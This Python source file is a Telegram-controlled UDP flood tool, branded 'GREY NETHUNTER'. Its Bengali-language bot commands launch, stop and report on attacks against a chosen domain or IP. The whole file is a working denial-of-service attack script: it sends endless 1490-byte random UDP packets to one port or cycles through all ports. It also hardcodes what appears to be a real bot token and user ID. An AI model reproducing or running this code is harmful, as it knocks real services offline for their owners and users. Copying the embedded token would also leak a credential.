""" Copyright (c) 2024-2025 GREY NETHUNTER
    Rebranded & Enhanced Aesthetics + Telegram Bot """

from platform import system
import os
import time
import random
import socket
import threading
from telegram import Update
from telegram.ext import Application, CommandHandler, ContextTypes

version = "9.9"

G = "\033[90m"
W = "\033[97m"
R = "\033[91m"
C = "\033[96m"
X = "\033[0m"

# ===== বট কনফিগ =====
BOT_TOKEN = "9096519567:AAGv7N9qj5OheR0LuSJbYh06nYx-VGcuGDA"
ALLOWED_USERS = [6330102345]            # শুধু এই ইউজার আইডি বট ব্যবহার করতে পারবে

# ===== গ্লোবাল স্টেট =====
attack_running = False
attack_thread = None
sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
bytes_data = random._urandom(1490)


# ===== মূল আক্রমণ লজিক =====
def attack_loop(ip, port, port_mode):
    global attack_running
    sent = 0

    if not port_mode:
        try:
            while attack_running:
                if port >= 65534:
                    port = 1
                elif port == 1900:
                    port = 1901
                sock.sendto(bytes_data, (ip, port))
                sent += 1
                port += 1
                if sent % 100 == 0:
                    print(f"\033[32;1mSent {sent} packets to {ip} through port: {port}\033[0m")
        except KeyboardInterrupt:
            print(f'\n{R}Attack stopped by GREY{X}')
    else:
        if port < 2 or port >= 65534:
            port = 2
        elif port == 1900:
            port = 1901
        try:
            while attack_running:
                sock.sendto(bytes_data, (ip, port))
                sent += 1
                if sent % 100 == 0:
                    print(f"\033[32;1mSent {sent} packets to {ip} through port: {port}\033[0m")
        except KeyboardInterrupt:
            print(f'\n{R}Attack stopped by GREY{X}')


# ===== অনুমতি যাচাই =====
def is_allowed(update: Update) -> bool:
    if not ALLOWED_USERS:
        return True
    return update.effective_user.id in ALLOWED_USERS


# ===== বট কমান্ডসমূহ =====
async def start_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_allowed(update):
        await update.message.reply_text("অনুমতি নেই")
        return
    await update.message.reply_text(
        "GREY ইঞ্জিন বট\n\n"
        "কমান্ড:\n"
        "/attack <ডোমেইন/IP> <পোর্ট|any> [y|n]\n"
        "   উদাহরণ: /attack example.com any\n"
        "   উদাহরণ: /attack 1.2.3.4 80 y\n"
        "/stop — আক্রমণ বন্ধ করুন\n"
        "/status — চলমান অবস্থা দেখুন"
    )


async def attack_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global attack_running, attack_thread

    if not is_allowed(update):
        await update.message.reply_text("অনুমতি নেই")
        return

    if attack_running:
        await update.message.reply_text("আক্রমণ ইতিমধ্যে চলছে। আগে /stop করুন।")
        return

    args = context.args
    if len(args) < 2:
        await update.message.reply_text("ব্যবহার: /attack <ডোমেইন/IP> <পোর্ট|any> [y|n]")
        return

    target = args[0]
    port_arg = args[1].lower()
    mode_arg = args[2].lower() if len(args) > 2 else "y"

    try:
        ip = socket.gethostbyname(target)
    except socket.gaierror:
        await update.message.reply_text("ডোমেইন/IP রিজলভ করা যায়নি")
        return

    if port_arg == "any":
        port_mode = False
        port = 2
    else:
        try:
            port = int(port_arg)
        except ValueError:
            await update.message.reply_text("পোর্ট সংখ্যা অথবা 'any' দিন")
            return
        if port < 1 or port > 65535:
            await update.message.reply_text("পোর্ট 1–65535 এর মধ্যে হতে হবে")
            return
        port_mode = (mode_arg != "n")

    attack_running = True
    attack_thread = threading.Thread(
        target=attack_loop,
        args=(ip, port, port_mode),
        daemon=True
    )
    attack_thread.start()

    await update.message.reply_text(
        f"আক্রমণ শুরু হয়েছে\nলক্ষ্য: {ip}\nপোর্ট: {'any' if not port_mode else port}\n"
        f"মোড: {'নির্দিষ্ট পোর্ট' if port_mode else 'সব পোর্ট'}"
    )


async def stop_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global attack_running
    if not is_allowed(update):
        await update.message.reply_text("অনুমতি নেই")
        return
    if not attack_running:
        await update.message.reply_text("কোনো আক্রমণ চলছে না")
        return
    attack_running = False
    await update.message.reply_text("থামানোর অনুরোধ পাঠানো হয়েছে।")


async def status_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_allowed(update):
        await update.message.reply_text("অনুমতি নেই")
        return
    await update.message.reply_text(
        f"স্টেটাস: {'চলছে' if attack_running else 'বন্ধ'}"
    )


def main():
    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start_cmd))
    app.add_handler(CommandHandler("attack", attack_cmd))
    app.add_handler(CommandHandler("stop", stop_cmd))
    app.add_handler(CommandHandler("status", status_cmd))

    print(f"{C}GREY বট চালু হচ্ছে...{X}")
    app.run_polling()


if __name__ == "__main__":
    main()
